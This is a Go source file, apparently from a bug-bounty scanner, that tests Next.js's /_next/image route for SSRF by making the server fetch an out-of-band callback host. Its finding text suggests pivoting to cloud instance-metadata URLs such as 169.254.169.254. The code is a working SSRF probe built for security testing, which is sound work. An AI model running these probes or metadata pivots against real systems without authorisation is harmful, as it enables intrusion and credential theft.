// Package imagessrf tests Next.js's built-in Image Optimization route
// (/_next/image) for Server-Side Request Forgery. The disclosed class
// is CVE-2026-94483 (GHSA-cjq9-62q9-8jv4, CVSS 8.3 High): "an
// attacker-controlled, allow-listed remote URL can lead to SSRF (e.g.
// to private IP ranges) during Image Optimization" -- fixed in Next.js
// 15.5.27 / 16.3.8 (so every 15.5.x release up to and including
// 15.5.26 ships this). Applications that never configure
// images.remotePatterns are not affected at all (the advisory says so
// explicitly).
//
// The official GitHub advisory, and every independent writeup checked
// while building this package (2026-10-07 -- SentinelOne/HivePro/
// Strix/OpenCVE/vulners summaries, the Next.js/Vercel September 2026
// security release post itself), withholds the exact allow-list bypass
// mechanism. The only hint given is "audit allow-listed remote URLs in
// images.remotePatterns for hosts that may not be trusted with their
// DNS entries" -- i.e. the likely real bug is that a hostname string
// can legitimately match the configured allow-list pattern while its
// DNS resolution (checked only at allow-list-match time, not pinned at
// actual fetch time) points at a private/internal IP an attacker
// controls. No public PoC reconstructs this.
//
// This package does NOT attempt to guess or reconstruct that
// undisclosed, DNS-dependent bypass -- this project never ships a
// detection check built on a guessed internal mechanism (see
// feedback_no_false_positives_by_design rule #11 / rscdos's own
// correction). Instead it directly, safely proves the generic
// precondition every image-optimizer SSRF (this CVE specifically, or a
// much more common bare misconfiguration -- an unrestricted or
// overly-broad images.remotePatterns entry) shares: can an attacker
// get this server to issue a real outbound HTTP request to a host of
// the attacker's own choosing through the "url" query parameter at
// all? That is proven here with a real Burp Collaborator callback -- a
// definitive, unambiguous signal no reflection/status-code heuristic
// can fake (see internal/oob's own doc comment) -- never inferred from
// a bare 200/400 status or response timing.
//
// Because this project has no way to control the DNS of a hostname
// already present on some unknown target's images.remotePatterns
// allow-list, a confirmed finding here proves the broader
// "attacker-controlled host is reachable through /_next/image"
// condition, not specifically the DNS-rebinding nuance the advisory
// alludes to. The description says so honestly rather than overclaiming
// the exact bypass mechanism -- the real-world impact (arbitrary SSRF
// from a single unauthenticated request) is identical either way and
// worth reporting at the same severity.
//
// Live-validated (2026-10-07) against a real, locally built and run
// Next.js 15.5.26 app (exact target version) with images.remotePatterns
// allowing one specific host: a plain-text listener standing in for an
// attacker's OOB host received a REAL, independently observed inbound
// HTTP GET the instant /_next/image?url=<that host>/... was requested
// -- while the identical request for a host NOT on the allow-list was
// rejected (HTTP 400) with zero connection ever reaching the listener.
// This confirms the core technique this package automates (an OOB
// Collaborator callback in place of the manual listener) actually works
// against the real, named target framework version, not just this
// package's own Go httptest simulation.
package imagessrf

import (
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/httpproxy"
	"bbtool/internal/oob"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const SeverityCritical = "critical"

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

func newClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
}

type fetchResult struct {
	status int
	rawReq string
}

func fetch(ctx context.Context, client *http.Client, targetURL string) (fetchResult, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return fetchResult{}, err
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return fetchResult{}, err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	return fetchResult{status: resp.StatusCode, rawReq: rawReq}, nil
}

// routeExists reports whether base+"/_next/image" behaves like a real
// route this application actually serves (any status other than a
// plain 404) rather than a path it doesn't have at all -- a cheap gate
// so this package never spends the slower OOB round-trip (tens of
// seconds waiting on a real Collaborator poll) against a target that
// was never going to have this endpoint. Not itself evidence of
// anything about the vulnerability.
func routeExists(ctx context.Context, client *http.Client, base string) bool {
	probeURL := base + "/_next/image?url=%2Fbbtool-placeholder-9f3c.png&w=256&q=75"
	res, err := fetch(ctx, client, probeURL)
	if err != nil {
		return false
	}
	return res.status != http.StatusNotFound
}

// Check actively tests baseURL (a scheme+host, e.g. "https://example.com")
// for an attacker-reachable outbound fetch through /_next/image.
// confirmer must be a real, connected OOB provider (Burp Collaborator);
// this package reports nothing at all when confirmer is nil -- the
// same discipline ssrf.testBlindOOB and log4shell already follow,
// because a status-code or timing-only signal here cannot distinguish
// "the request reached an attacker host" from "the request was
// rejected before ever leaving this server."
func Check(ctx context.Context, baseURL string, confirmer oob.Confirmer, onAttempt func(string)) []Finding {
	if confirmer == nil {
		return nil
	}
	base := strings.TrimRight(baseURL, "/")
	client := newClient(ctx)

	if onAttempt != nil {
		onAttempt("imagessrf: checking for the Next.js Image Optimization route at " + base + "/_next/image")
	}
	if !routeExists(ctx, client, base) {
		return nil
	}

	var lastRawReq, lastTestURL string
	if onAttempt != nil {
		onAttempt("imagessrf: attempting out-of-band SSRF confirmation via /_next/image?url=<attacker-controlled host>")
	}
	confirmed, detail, err := confirmer.Confirm(ctx, func(host string) error {
		targetURL := base + "/_next/image?url=" + url.QueryEscape("http://"+host+"/bbtool-ssrf-probe.png") + "&w=256&q=75"
		lastTestURL = targetURL
		res, ferr := fetch(ctx, client, targetURL)
		if ferr != nil {
			return ferr
		}
		lastRawReq = res.rawReq
		return nil
	})
	if err != nil || !confirmed {
		return nil
	}

	return []Finding{
		{
			Title:    "Next.js Image Optimization Server-Side Request Forgery (CVE-2026-94483 allow-list bypass class)",
			Severity: SeverityCritical,
			Description: fmt.Sprintf(
				"This application's Next.js Image Optimization endpoint (%s/_next/image) made a real, independently-"+
					"confirmed outbound HTTP request to an attacker-chosen host supplied in its 'url' query parameter -- "+
					"proven by a genuine out-of-band callback, not a status code or timing guess. This is the SSRF class "+
					"disclosed as CVE-2026-94483 / GHSA-cjq9-62q9-8jv4 (CVSS 8.3 High, fixed in Next.js 15.5.27/16.3.8): "+
					"\"an attacker-controlled, allow-listed remote URL can lead to SSRF (e.g. to private IP ranges) during "+
					"Image Optimization\". The official advisory does not disclose the exact allow-list bypass technique "+
					"(likely a DNS-rebinding-style attack against a host whose hostname string matches images.remotePatterns "+
					"but whose resolved IP isn't re-validated at fetch time), so this check proves the broader, equally "+
					"serious precondition directly -- an attacker-chosen host IS reachable through this endpoint -- rather "+
					"than guessing at that undisclosed nuance. Chain this by substituting a cloud instance-metadata URL "+
					"(http://169.254.169.254/latest/meta-data/, http://metadata.google.internal/computeMetadata/v1/, "+
					"http://169.254.169.254/metadata/instance?api-version=2021-02-01) or an internal/private IP for the "+
					"'url' value to pivot further -- the image optimizer will attempt to decode whatever bytes come back as "+
					"an image, so a non-image response there will itself error, but the outbound request still reaches the "+
					"target as this callback proves. Audit images.remotePatterns in next.config.js for overly broad "+
					"patterns and upgrade Next.js to >=15.5.27 (or >=16.3.8).",
				base,
			),
			Evidence:   "Out-of-band interaction confirmed: " + detail,
			URL:        lastTestURL,
			Exploited:  true,
			RawRequest: lastRawReq,
		},
	}
}

// CheckHost is a convenience wrapper for callers that only have a bare
// scheme and host (no path) -- e.g. the once-per-host asset loop in
// internal/scan/scan.go.
func CheckHost(ctx context.Context, scheme, host string, confirmer oob.Confirmer, onAttempt func(string)) []Finding {
	u := &url.URL{Scheme: scheme, Host: host}
	return Check(ctx, u.String(), confirmer, onAttempt)
}
